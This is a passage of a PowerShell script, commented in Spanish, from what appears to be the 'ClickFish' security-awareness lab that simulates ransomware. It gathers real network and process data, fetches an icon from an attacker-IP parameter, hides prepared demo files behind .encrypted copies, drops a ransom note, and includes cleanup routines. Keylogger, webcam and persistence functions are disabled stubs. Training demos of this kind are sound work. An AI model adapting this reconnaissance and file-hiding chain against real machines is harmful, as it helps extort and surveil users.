$ipList = @(Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notlike "169.254*" } | Select-Object -ExpandProperty IPAddress)
$dns = @(Get-DnsClientServerAddress -AddressFamily IPv4 | ForEach-Object { $_.ServerAddresses } | Where-Object { $_ })
$routes = @(Get-NetRoute -DestinationPrefix "0.0.0.0/0" | Select-Object -First 3 | ForEach-Object {
    @{ interface = $_.InterfaceAlias; next_hop = $_.NextHop; route_metric = $_.RouteMetric }
})
Send-LabEvent -Type "network" -Severity "high" -Data @{
    ip_addresses = $ipList
    dns_servers = $dns
    default_routes = $routes
    note = "Estos datos facilitan reconocimiento de red y movimiento lateral."
}

$procSample = @(Get-Process | Sort-Object CPU -Descending | Select-Object -First 12 | ForEach-Object {
    @{ name = $_.ProcessName; id = $_.Id; cpu = [math]::Round(($_.CPU), 2); memory_mb = [math]::Round($_.WorkingSet64 / 1MB, 1) }
})
Send-LabEvent -Type "processes" -Severity "medium" -Data @{
    count = (Get-Process).Count
    sample = $procSample
    note = "Procesos revelan herramientas de seguridad, navegadores y apps abiertas."
}

$taskExists = $false
try { $taskExists = [bool](Get-ScheduledTask -TaskName "System Health Check" -ErrorAction SilentlyContinue) } catch {
    Send-LabEvent -Type "persistence_check_error" -Severity "low" -Data @{ error = $_.Exception.Message; task = "System Health Check"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
}
$runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
$runEntries = @()
if (Test-Path $runKey) {
    $props = Get-ItemProperty $runKey
    $props.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } | Select-Object -First 8 | ForEach-Object {
$runEntries += @{ name = $_.Name; present = $true }
    }
}
Send-LabEvent -Type "persistence_check" -Severity "critical" -Data @{
    scheduled_task_system_health_check_present = $taskExists
    hkcu_run_entries_sample = $runEntries
    startup_folder = [Environment]::GetFolderPath("Startup")
    safety = "Este script solo comprueba ubicaciones. No crea persistencia."
}

Send-LabEvent -Type "credentials_simulated" -Severity "critical" -Data @{
    simulated = $true
    examples = @(
@{ source = "browser"; status = "SIMULADO"; risk = "Sesiones y contraseñas guardadas podrían ser objetivo." },
@{ source = "wifi"; status = "SIMULADO"; risk = "Perfiles Wi-Fi podrían revelar acceso a redes." }
    )
    safety = "No se extraen contraseñas reales."
}

Send-LabEvent -Type "screenshot_simulated" -Severity "medium" -Data @{
    simulated = $true
    message = "Una captura real podría revelar correos, chats, documentos o paneles internos."
    safety = "No se captura pantalla en esta demo."
}

Send-LabEvent -Type "network_discovery_simulated" -Severity "high" -Data @{
    simulated = $true
    hosts = @(
@{ ip = "192.168.1.1"; role = "gateway"; risk = "Punto de entrada a la red local" },
@{ ip = "192.168.1.10"; role = "workstation"; risk = "Posible movimiento lateral" },
@{ ip = "192.168.1.20"; role = "printer/nas"; risk = "Dispositivo interno expuesto" }
    )
    safety = "No se escanea la red. Datos de ejemplo."
}

# Write-Host "Demo completada. Revisa el panel."


############################################################

# LEGACY: funcion simulada / no activa en la cadena de demo segura.
# Esta funcion no forma parte de Start-ClickFishDemo ni de la ejecucion normal de la demo.
# Funcion de ransomware visual para demostracion
function Start-VisualRansomware {
    param([string]$AttackerIP = "127.0.0.1", [int]$AttackerPort = 4444)
    Send-LabEvent -Type "visual_payload_simulated" -Severity "critical" -Data @{ status = "disabled stub"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
}



# Prepara icono visual para los archivos de demo con extension .encrypted.
# Solo afecta al usuario actual y solo a la extension de la maqueta.
function Install-ClickFishEncryptedIcon {
    param(
        [string]$AttackerIP = "127.0.0.1",
        [int]$HttpPort = 8080
    )

    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    Send-LabEvent -Type "icon_install_start" -Severity "medium" -Data @{ target = ".encrypted"; attacker_ip = $AttackerIP; http_port = $HttpPort; timestamp = $timestamp }

    try {
        $demoDir = Initialize-ClickFishDemoDir
        $iconPath = Join-Path $demoDir "applicationpgpencrypted_92766.ico"
        $iconUrl = "http://$AttackerIP`:$HttpPort/applicationpgpencrypted_92766.ico"

        try {
            Invoke-WebRequest -Uri $iconUrl -OutFile $iconPath -UseBasicParsing -ErrorAction Stop
            Send-LabEvent -Type "icon_download_ok" -Severity "low" -Data @{ path = $iconPath; url = $iconUrl; timestamp = $timestamp }
        }
        catch {
            Send-LabEvent -Type "icon_download_error" -Severity "medium" -Data @{ error = $_.Exception.Message; url = $iconUrl; path = $iconPath; timestamp = $timestamp }
        }

        if (!(Test-Path $iconPath)) {
            throw "No se pudo obtener el icono de demo desde HTTP."
        }

        $iconFile = Get-Item -LiteralPath $iconPath -ErrorAction Stop
        if ($iconFile.Length -le 0) {
            throw "Icono descargado inválido: tamaño 0 bytes."
        }

        Remove-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\FileExts\.encrypted\UserChoice" -Recurse -Force -ErrorAction SilentlyContinue

        New-Item -Path "HKCU:\Software\Classes\.encrypted" -Force | Out-Null
        Set-Item -Path "HKCU:\Software\Classes\.encrypted" -Value "ClickFishEncryptedFile"

        New-Item -Path "HKCU:\Software\Classes\ClickFishEncryptedFile" -Force | Out-Null
        Set-Item -Path "HKCU:\Software\Classes\ClickFishEncryptedFile" -Value "Archivo cifrado ClickFish"

        New-Item -Path "HKCU:\Software\Classes\ClickFishEncryptedFile\DefaultIcon" -Force | Out-Null
        Set-Item -Path "HKCU:\Software\Classes\ClickFishEncryptedFile\DefaultIcon" -Value "`"$iconPath`",0"

        New-Item -Path "HKCU:\Software\Classes\ClickFishEncryptedFile\shell\open\command" -Force | Out-Null
        Set-Item -Path "HKCU:\Software\Classes\ClickFishEncryptedFile\shell\open\command" -Value 'notepad.exe "%1"' 

        $encryptedExtValue = $null
        $progidValue = $null
        $defaultIconValue = $null
        try { $encryptedExtValue = (Get-Item "HKCU:\Software\Classes\.encrypted").GetValue("") } catch {}
        try { $progidValue = (Get-Item "HKCU:\Software\Classes\ClickFishEncryptedFile").GetValue("") } catch {}
        try { $defaultIconValue = (Get-Item "HKCU:\Software\Classes\ClickFishEncryptedFile\DefaultIcon").GetValue("") } catch {}

        $registryState = [ordered]@{
            extension = $encryptedExtValue
            progid = $progidValue
            default_icon = $defaultIconValue
            icon_path = $iconPath
            icon_exists = $true
            icon_size = $iconFile.Length
            timestamp = $timestamp
        }

        Send-LabEvent -Type "icon_registry_ok" -Severity "low" -Data $registryState

        try {
            [ShellNotify]::SHChangeNotify(0x08000000, 0x0000, [IntPtr]::Zero, [IntPtr]::Zero)
            ie4uinit.exe -ClearIconCache | Out-Null
            ie4uinit.exe -show | Out-Null
            Send-LabEvent -Type "icon_refresh_done" -Severity "low" -Data @{ status = "ok"; timestamp = $timestamp }
        }
        catch {
            Send-LabEvent -Type "icon_refresh_error" -Severity "medium" -Data @{ error = $_.Exception.Message; timestamp = $timestamp }
        }

        Test-ClickFishEncryptedIconState -DemoDir $demoDir -AttackerIP $AttackerIP -HttpPort $HttpPort | Out-Null
    }
    catch {
        Send-LabEvent -Type "icon_error" -Severity "medium" -Data @{ error = $_.Exception.Message; timestamp = $timestamp }
    }
}

function Remove-ClickFishEncryptedIcon {
    try {
        $demoDir = Initialize-ClickFishDemoDir
        Remove-Item -Path "HKCU:\Software\Classes\.encrypted" -Recurse -Force -ErrorAction SilentlyContinue
        Remove-Item -Path "HKCU:\Software\Classes\ClickFishEncryptedFile" -Recurse -Force -ErrorAction SilentlyContinue
        Restore-OriginalWallpaper -DemoDir $demoDir | Out-Null
        ie4uinit.exe -show | Out-Null
        Send-LabEvent -Type "encrypted_icon_removed" -Severity "low" -Data @{
            extension = ".encrypted"
            timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        }
    }
    catch {
        Send-LabEvent -Type "encrypted_icon_remove_error" -Severity "low" -Data @{ error = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    }
}

# Funcion de ransomware en memoria si falla la descarga
function Start-RansomwareInMemory {
    param(
        [string]$AttackerIP = "127.0.0.1",
        [int]$AttackerPort = 4444
    )

    $demoDir = Initialize-ClickFishDemoDir

    # Limpieza segura de ejecuciones anteriores: solo manifiestos ClickFish.
    try {
        Restore-DemoOriginalFiles -DemoDir $demoDir | Out-Null
        Remove-DemoEncryptedCopies -DemoDir $demoDir | Out-Null
    }
    catch {
        Send-LabEvent -Type "pre_demo_cleanup_error" -Severity "low" -Data @{ error = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    }

    $MaxPreparedFilesToProcess = 80
    $MaxFileSizeMB = 5
    $preparedManifestPath = Get-PreparedDemoManifestPath -DemoDir $demoDir

    if (-not (Test-Path -LiteralPath $preparedManifestPath)) {
        Send-LabEvent -Type "prepared_manifest_missing" -Severity "low" -Data @{ demo_dir = $demoDir; manifest = $preparedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        Write-Host "Manifiesto preparado faltante: ejecute PREPARAR_ESCENARIO_DEMO.ps1 antes de iniciar la demo."
        return
    }

    $demoFiles = Load-PreparedDemoFiles -DemoDir $demoDir
    $preparedPaths = @()

    foreach ($entry in @($demoFiles)) {
        if ($entry.created_by_clickfish -eq $true) {
            foreach ($p in @($entry.path)) {
                if (-not [string]::IsNullOrWhiteSpace([string]$p)) {
                    $preparedPaths += [pscustomobject]@{
                        path = [string]$p
                        name = $entry.name
                        scenario_group = $entry.scenario_group
                        is_primary_demo_file = $entry.is_primary_demo_file
                    }
                }
            }
        }
    }

    $preparedPaths = @($preparedPaths | Where-Object { $_.path -and (Test-Path -LiteralPath $_.path) } | Select-Object -First $MaxPreparedFilesToProcess)

    Send-LabEvent -Type "demo_files_prepared" -Severity "low" -Data @{ source = $preparedManifestPath; count = $preparedPaths.Count; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    Send-LabEvent -Type "ransomware_start" -Severity "critical" -Data @{ attacker_ip = $AttackerIP; attacker_port = $AttackerPort; prepared_count = $preparedPaths.Count; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }

    Install-ClickFishEncryptedIcon -AttackerIP $AttackerIP -HttpPort 8080
    Backup-OriginalWallpaper -DemoDir $demoDir
    Set-ClickFishWallpaper -DemoDir $demoDir

    $encryptedCount = 0
    $filesList = @()
    $skippedTooLarge = 0
    $skippedLimit = 0
    $skippedExisting = 0
    $skippedMissing = 0

    foreach ($prepared in $preparedPaths) {
        if ($encryptedCount -ge $MaxPreparedFilesToProcess) {
            $skippedLimit++
            break
        }

        $path = [string]$prepared.path
        if (-not (Test-Path -LiteralPath $path)) {
            $skippedMissing++
            Send-LabEvent -Type "file_protect_error" -Severity "low" -Data @{ original = $path; reason = "Archivo preparado no encontrado"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
            continue
        }

        try {
            $file = Get-Item -LiteralPath $path -Force -ErrorAction Stop
        }
        catch {
            $skippedMissing++
            Send-LabEvent -Type "file_protect_error" -Severity "low" -Data @{ original = $path; reason = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
            continue
        }

        if ($file.Length -gt ($MaxFileSizeMB * 1MB)) {
            $skippedTooLarge++
            continue
        }

        $newName = "{0}.encrypted" -f $file.FullName
        if (Test-Path -LiteralPath $newName) {
            try {
                Remove-Item -LiteralPath $newName -Force -ErrorAction Stop
                $skippedExisting++
            }
            catch {
                Send-LabEvent -Type "file_protect_error" -Severity "medium" -Data @{ original = $file.FullName; encrypted = $newName; error = "No se pudo eliminar copia anterior: $($_.Exception.Message)"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
                continue
            }
        }

        try {
            $sha256Original = (Get-FileHash -Algorithm SHA256 -LiteralPath $file.FullName).Hash
            $protectionData = Protect-DemoFileContent -SourcePath $file.FullName -DestinationPath $newName
            $encryptedItem = Get-Item -LiteralPath $newName -Force -ErrorAction Stop

            if ($encryptedItem.Length -le 0) {
                throw "La copia .encrypted se creo vacia"
            }

            $sha256Encrypted = (Get-FileHash -Algorithm SHA256 -LiteralPath $newName).Hash
            Send-LabEvent -Type "file_protect_ok" -Severity "low" -Data @{ original = $file.FullName; encrypted = $newName; original_size = $protectionData.original_size; encrypted_size = $protectionData.encrypted_size; sha256_original = $sha256Original; sha256_encrypted = $sha256Encrypted; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }

            $manifestEntry = [ordered]@{
                original_path = $file.FullName
                encrypted_path = $newName
                original_attributes = $file.Attributes.ToString()
                original_size = $file.Length
                encrypted_size = $encryptedItem.Length
                sha256_original = $sha256Original
                sha256_encrypted = $sha256Encrypted
                prepared_manifest_source = $preparedManifestPath
                created_by_clickfish = $true
                scenario_group = $prepared.scenario_group
                is_primary_demo_file = $prepared.is_primary_demo_file
                action = "hidden"
                timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
            }

            $hidden = Hide-DemoOriginalFile -OriginalPath $file.FullName -EncryptedPath $newName -DemoDir $demoDir -Entry $manifestEntry
            $filesList += @{
                original = $file.FullName
                encrypted = $newName
                size = $file.Length
                original_hidden = $hidden
            }
            $encryptedCount++
        }
        catch {
            Send-LabEvent -Type "file_protect_error" -Severity "medium" -Data @{ original = $file.FullName; encrypted = $newName; error = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    try { [ShellNotify]::SHChangeNotify(0x08000000, 0, [IntPtr]::Zero, [IntPtr]::Zero) } catch {}
    try { ie4uinit.exe -show | Out-Null } catch {}

    Send-LabEvent -Type "files_encrypted" -Severity "critical" -Data @{ count = $encryptedCount; files = $filesList; skipped_size = $skippedTooLarge; skipped_limit = $skippedLimit; skipped_existing = $skippedExisting; skipped_missing = $skippedMissing; max_files = $MaxPreparedFilesToProcess; max_size_mb = $MaxFileSizeMB; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }

    $desktop = [Environment]::GetFolderPath("Desktop")
    $ransomNote = @"
============================================
SU COMPUTADORA HA SIDO CIFRADA
============================================

Demostracion controlada ClickFish.
Los archivos de demo en el Escritorio han sido sustituidos visualmente por copias .encrypted.

Ubicacion: Escritorio de usuario.

No se han cifrado archivos reales. Use el panel de recuperacion o cierre la ventana para restaurar la maqueta.

ID: $($env:COMPUTERNAME)-$(Get-Random)
"@

    $ransomNotePath = Join-Path $desktop "LEAME_SU_ARCHIVOS_HAN_SIDO_CIFRADOS.txt"
    $ransomNote | Out-File -FilePath $ransomNotePath -Force -Encoding UTF8
    Send-LabEvent -Type "ransom_note_created" -Severity "critical" -Data @{ path = $ransomNotePath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }

    Show-RansomwareWindow -AttackerIP $AttackerIP -AttackerPort $AttackerPort
}


# (Eliminada la definicion duplicada de Show-RansomwareWindow; la implementacion única válida está definida más abajo.)

# LEGACY: funcion simulada / no activa en la cadena de demo segura.
# Funcion para crear persistencia
function Create-Persistence {
    param([string]$AttackerIP = "127.0.0.1", [int]$AttackerPort = 4444)
    Send-LabEvent -Type "persistence_simulated" -Severity "critical" -Data @{ method = "legacy stub"; status = "not executed in safe demo"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
}


# LEGACY: funcion simulada / no activa en la cadena de demo segura.
# Funcion para capturar pantalla
function Take-Screenshot {
    param([string]$AttackerIP = "127.0.0.1", [int]$AttackerPort = 4444)
    Send-LabEvent -Type "screenshot_simulated" -Severity "high" -Data @{ status = "visual-only stub"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
}


# LEGACY: funcion simulada / no activa en la cadena de demo segura.
# Funcion para grabar audio
function Record-Audio {
    param([string]$AttackerIP = "127.0.0.1", [int]$AttackerPort = 4444, [int]$Duration = 10)
    Send-LabEvent -Type "audio_capture_simulated" -Severity "high" -Data @{ status = "disabled stub"; duration = $Duration; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
}


# LEGACY: funcion simulada / no activa en la cadena de demo segura.
# Funcion para activar webcam
function Start-Webcam {
    param([string]$AttackerIP = "127.0.0.1", [int]$AttackerPort = 4444)
    Send-LabEvent -Type "webcam_capture_simulated" -Severity "high" -Data @{ status = "disabled stub"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
}


# LEGACY: funcion simulada / no activa en la cadena de demo segura.
# Funcion para keylogger
function Start-Keylogger {
    param([string]$AttackerIP = "127.0.0.1", [int]$AttackerPort = 4444, [int]$Duration = 30)
    Send-LabEvent -Type "keylogger_simulated" -Severity "high" -Data @{ status = "disabled stub"; duration = $Duration; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
}



# =========================
# CLICKFISH LAB SAFE DEMO OVERRIDES
# =========================

function Get-DemoTargetDirs {
    $demoDir = Initialize-ClickFishDemoDir
    return @(Ensure-ClickFishDemoSampleFiles -DemoDir $demoDir)
}


function Restore-DemoOriginalFiles {
    param(
        [string]$DemoDir = $(Initialize-ClickFishDemoDir)
    )

    $encryptedManifestPath = Get-EncryptedManifestPath -DemoDir $DemoDir
    $preparedManifestPath = Get-PreparedDemoManifestPath -DemoDir $DemoDir
    $restored = 0
    $failed = 0
    $originals = @()

    if (Test-Path -LiteralPath $encryptedManifestPath) {
        try {
            $raw = Get-Content -LiteralPath $encryptedManifestPath -Raw -ErrorAction Stop
            $entries = if ([string]::IsNullOrWhiteSpace($raw)) { @() } else { @($raw | ConvertFrom-Json -ErrorAction Stop) }
            foreach ($entry in @($entries)) {
                foreach ($p in @($entry.original_path)) {
                    if (-not [string]::IsNullOrWhiteSpace([string]$p)) { $originals += [string]$p }
                }
            }
        }
        catch {
            Send-LabEvent -Type "original_restore_error" -Severity "low" -Data @{ error = $_.Exception.Message; path = $encryptedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    # Fallback/segunda pasada: prepared_demo_files.json. No toca nada no registrado.
    if (Test-Path -LiteralPath $preparedManifestPath) {
        try {
            $raw = Get-Content -LiteralPath $preparedManifestPath -Raw -ErrorAction Stop
            $entries = if ([string]::IsNullOrWhiteSpace($raw)) { @() } else { @($raw | ConvertFrom-Json -ErrorAction Stop) }
            foreach ($entry in @($entries)) {
                if ($entry.created_by_clickfish -eq $true) {
                    foreach ($p in @($entry.path)) {
                        if (-not [string]::IsNullOrWhiteSpace([string]$p)) { $originals += [string]$p }
                    }
                }
            }
        }
        catch {
            Send-LabEvent -Type "prepared_manifest_read_error" -Severity "low" -Data @{ error = $_.Exception.Message; path = $preparedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    $originals = @($originals | Where-Object { $_ -and $_.Trim() -ne "" } | Select-Object -Unique)

    foreach ($p in $originals) {
        try {
            if (Test-Path -LiteralPath $p) {
                $item = Get-Item -LiteralPath $p -Force -ErrorAction Stop
                $item.Attributes = $item.Attributes -band (-bnot [System.IO.FileAttributes]::Hidden)
                $item.Attributes = $item.Attributes -band (-bnot [System.IO.FileAttributes]::System)
                $item.Attributes = $item.Attributes -band (-bnot [System.IO.FileAttributes]::ReadOnly)
                $item.Attributes = [System.IO.FileAttributes]::Archive
                $restored++
            }
        }
        catch {
            $failed++
            Send-LabEvent -Type "original_restore_error" -Severity "low" -Data @{ error = $_.Exception.Message; original_path = $p; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    try { [ShellNotify]::SHChangeNotify(0x08000000, 0, [IntPtr]::Zero, [IntPtr]::Zero) } catch {}
    try { ie4uinit.exe -show | Out-Null } catch {}

    Send-LabEvent -Type "original_restore_ok" -Severity "low" -Data @{ restored = $restored; failed = $failed; manifest = $encryptedManifestPath; prepared_manifest = $preparedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    Send-LabEvent -Type "desktop_restore_complete" -Severity "low" -Data @{ restored = $restored; failed = $failed; manifest = $encryptedManifestPath; prepared_manifest = $preparedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    return $restored
}


function Remove-DemoEncryptedCopies {
    param(
        [string]$DemoDir = $(Initialize-ClickFishDemoDir)
    )

    $encryptedManifestPath = Get-EncryptedManifestPath -DemoDir $DemoDir
    $preparedManifestPath = Get-PreparedDemoManifestPath -DemoDir $DemoDir
    $removed = 0
    $failed = 0
    $encryptedPaths = @()

    if (Test-Path -LiteralPath $encryptedManifestPath) {
        try {
            $raw = Get-Content -LiteralPath $encryptedManifestPath -Raw -ErrorAction Stop
            $entries = if ([string]::IsNullOrWhiteSpace($raw)) { @() } else { @($raw | ConvertFrom-Json -ErrorAction Stop) }
            foreach ($entry in @($entries)) {
                foreach ($enc in @($entry.encrypted_path)) {
                    if (-not [string]::IsNullOrWhiteSpace([string]$enc)) { $encryptedPaths += [string]$enc }
                }
                foreach ($orig in @($entry.original_path)) {
                    if (-not [string]::IsNullOrWhiteSpace([string]$orig)) { $encryptedPaths += ("{0}.encrypted" -f [string]$orig) }
                }
            }
        }
        catch {
            Send-LabEvent -Type "encrypted_copies_remove_error" -Severity "low" -Data @{ error = $_.Exception.Message; path = $encryptedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    # Fallback seguro: solo copias asociadas a archivos preparados por ClickFish.
    if (Test-Path -LiteralPath $preparedManifestPath) {
        try {
            $raw = Get-Content -LiteralPath $preparedManifestPath -Raw -ErrorAction Stop
            $entries = if ([string]::IsNullOrWhiteSpace($raw)) { @() } else { @($raw | ConvertFrom-Json -ErrorAction Stop) }
            foreach ($entry in @($entries)) {
                if ($entry.created_by_clickfish -eq $true) {
                    foreach ($orig in @($entry.path)) {
                        if (-not [string]::IsNullOrWhiteSpace([string]$orig)) { $encryptedPaths += ("{0}.encrypted" -f [string]$orig) }
                    }
                }
            }
        }
        catch {
            Send-LabEvent -Type "prepared_manifest_read_error" -Severity "low" -Data @{ error = $_.Exception.Message; path = $preparedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    $encryptedPaths = @($encryptedPaths | Where-Object { $_ -and $_.Trim() -ne "" } | Select-Object -Unique)

    foreach ($encPath in $encryptedPaths) {
        try {
            if (Test-Path -LiteralPath $encPath) {
                Remove-Item -LiteralPath $encPath -Force -ErrorAction Stop
                $removed++
            }
        }
        catch {
            $failed++
            Send-LabEvent -Type "encrypted_copies_remove_error" -Severity "low" -Data @{ error = $_.Exception.Message; path = $encPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    # Nota de rescate generada por la demo.
    try {
        $desktop = [Environment]::GetFolderPath("Desktop")
        $notePath = Join-Path $desktop "LEAME_SU_ARCHIVOS_HAN_SIDO_CIFRADOS.txt"
        if (Test-Path -LiteralPath $notePath) {
            Remove-Item -LiteralPath $notePath -Force -ErrorAction SilentlyContinue
            $removed++
        }
    } catch {}

    if (Test-Path -LiteralPath $encryptedManifestPath) {
        Remove-Item -LiteralPath $encryptedManifestPath -Force -ErrorAction SilentlyContinue
    }

    try { [ShellNotify]::SHChangeNotify(0x08000000, 0, [IntPtr]::Zero, [IntPtr]::Zero) } catch {}
    try { ie4uinit.exe -show | Out-Null } catch {}

    Send-LabEvent -Type "ransomware_remove_encrypted_copies" -Severity "low" -Data @{ removed = $removed; failed = $failed; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    Send-LabEvent -Type "encrypted_copies_removed" -Severity "low" -Data @{ removed = $removed; failed = $failed; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    return $removed
}


function Clear-ClickFishPreparedScenario {
    param(
        [string]$DemoDir = $(Initialize-ClickFishDemoDir)
    )

    $encryptedManifestPath = Get-EncryptedManifestPath -DemoDir $DemoDir
    $preparedManifestPath = Get-PreparedDemoManifestPath -DemoDir $DemoDir
    $desktop = [Environment]::GetFolderPath("Desktop")

    $originalPaths = @()
    $encryptedPaths = @()
    $deletedOriginals = 0
    $deletedEncrypted = 0
    $deletedNotes = 0
    $deletedFolders = 0
    $failed = 0

    function _AddPathSafe {
        param([object]$Value, [ref]$Collection)
        foreach ($v in @($Value)) {
            if (-not [string]::IsNullOrWhiteSpace([string]$v)) {
                $Collection.Value += [string]$v
            }
        }
    }

    function _IsUnderDesktop {
        param([string]$Path)
        try {
            $full = [System.IO.Path]::GetFullPath($Path)
            $root = [System.IO.Path]::GetFullPath($desktop).TrimEnd([System.IO.Path]::DirectorySeparatorChar, [System.IO.Path]::AltDirectorySeparatorChar)
            return $full.StartsWith($root, [System.StringComparison]::OrdinalIgnoreCase)
        }
        catch { return $false }
    }

    if (Test-Path -LiteralPath $encryptedManifestPath) {
        try {
            $raw = Get-Content -LiteralPath $encryptedManifestPath -Raw -ErrorAction Stop
            $entries = if ([string]::IsNullOrWhiteSpace($raw)) { @() } else { @($raw | ConvertFrom-Json -ErrorAction Stop) }
            foreach ($entry in @($entries)) {
                _AddPathSafe -Value $entry.original_path -Collection ([ref]$originalPaths)
                _AddPathSafe -Value $entry.encrypted_path -Collection ([ref]$encryptedPaths)
                foreach ($orig in @($entry.original_path)) {
                    if (-not [string]::IsNullOrWhiteSpace([string]$orig)) {
                        $encryptedPaths += ("{0}.encrypted" -f [string]$orig)
                    }
                }
            }
        }
        catch {
            $failed++
            Send-LabEvent -Type "scenario_cleanup_error" -Severity "low" -Data @{ step = "read_encrypted_manifest"; error = $_.Exception.Message; path = $encryptedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    if (Test-Path -LiteralPath $preparedManifestPath) {
        try {
            $raw = Get-Content -LiteralPath $preparedManifestPath -Raw -ErrorAction Stop
            $entries = if ([string]::IsNullOrWhiteSpace($raw)) { @() } else { @($raw | ConvertFrom-Json -ErrorAction Stop) }
            foreach ($entry in @($entries)) {
                if ($entry.created_by_clickfish -eq $true) {
                    foreach ($orig in @($entry.path)) {
                        if (-not [string]::IsNullOrWhiteSpace([string]$orig)) {
                            $originalPaths += [string]$orig
                            $encryptedPaths += ("{0}.encrypted" -f [string]$orig)
                        }
                    }
                }
            }
        }
        catch {
            $failed++
            Send-LabEvent -Type "scenario_cleanup_error" -Severity "low" -Data @{ step = "read_prepared_manifest"; error = $_.Exception.Message; path = $preparedManifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    $originalPaths = @($originalPaths | Where-Object { $_ -and $_.Trim() -ne "" } | Select-Object -Unique)
    $encryptedPaths = @($encryptedPaths | Where-Object { $_ -and $_.Trim() -ne "" } | Select-Object -Unique)

    foreach ($encPath in $encryptedPaths) {
        try {
            if ((Test-Path -LiteralPath $encPath) -and (_IsUnderDesktop -Path $encPath)) {
                Remove-Item -LiteralPath $encPath -Force -ErrorAction Stop
                $deletedEncrypted++
            }
        }
        catch {
            $failed++
            Send-LabEvent -Type "scenario_cleanup_error" -Severity "low" -Data @{ step = "delete_encrypted"; error = $_.Exception.Message; path = $encPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    foreach ($origPath in $originalPaths) {
        try {
            if ((Test-Path -LiteralPath $origPath) -and (_IsUnderDesktop -Path $origPath)) {
                $item = Get-Item -LiteralPath $origPath -Force -ErrorAction Stop
                $item.Attributes = $item.Attributes -band (-bnot [System.IO.FileAttributes]::Hidden)
                $item.Attributes = $item.Attributes -band (-bnot [System.IO.FileAttributes]::System)
                $item.Attributes = $item.Attributes -band (-bnot [System.IO.FileAttributes]::ReadOnly)
                Remove-Item -LiteralPath $origPath -Force -ErrorAction Stop
                $deletedOriginals++
            }
        }
        catch {
            $failed++
            Send-LabEvent -Type "scenario_cleanup_error" -Severity "low" -Data @{ step = "delete_original"; error = $_.Exception.Message; path = $origPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    try {
        $notePath = Join-Path $desktop "LEAME_SU_ARCHIVOS_HAN_SIDO_CIFRADOS.txt"
        if (Test-Path -LiteralPath $notePath) {
            Remove-Item -LiteralPath $notePath -Force -ErrorAction Stop
            $deletedNotes++
        }
    } catch { $failed++ }

    foreach ($folderName in @('Clientes','Facturas','Proyectos','RRHH','Informes','Fotos_Evento')) {
        try {
            $folderPath = Join-Path $desktop $folderName
            if (Test-Path -LiteralPath $folderPath) {
                $remaining = @(Get-ChildItem -LiteralPath $folderPath -Force -ErrorAction SilentlyContinue)
                if ($remaining.Count -eq 0) {
                    Remove-Item -LiteralPath $folderPath -Force -ErrorAction Stop
                    $deletedFolders++
                }
            }
        } catch {
            $failed++
            Send-LabEvent -Type "scenario_cleanup_error" -Severity "low" -Data @{ step = "delete_folder"; error = $_.Exception.Message; folder = $folderName; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    foreach ($manifest in @($encryptedManifestPath, $preparedManifestPath)) {
        try {
            if (Test-Path -LiteralPath $manifest) {
                Remove-Item -LiteralPath $manifest -Force -ErrorAction Stop
            }
        } catch { $failed++ }
    }

    try { [ShellNotify]::SHChangeNotify(0x08000000, 0, [IntPtr]::Zero, [IntPtr]::Zero) } catch {}
    try { ie4uinit.exe -show | Out-Null } catch {}

    Send-LabEvent -Type "scenario_full_cleanup_complete" -Severity "low" -Data @{
        deleted_originals = $deletedOriginals
        deleted_encrypted = $deletedEncrypted
        deleted_notes = $deletedNotes
        deleted_folders = $deletedFolders
        failed = $failed
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    }

    return [pscustomobject]@{
        DeletedOriginals = $deletedOriginals
        DeletedEncrypted = $deletedEncrypted
        DeletedNotes = $deletedNotes
        DeletedFolders = $deletedFolders
        Failed = $failed
    }
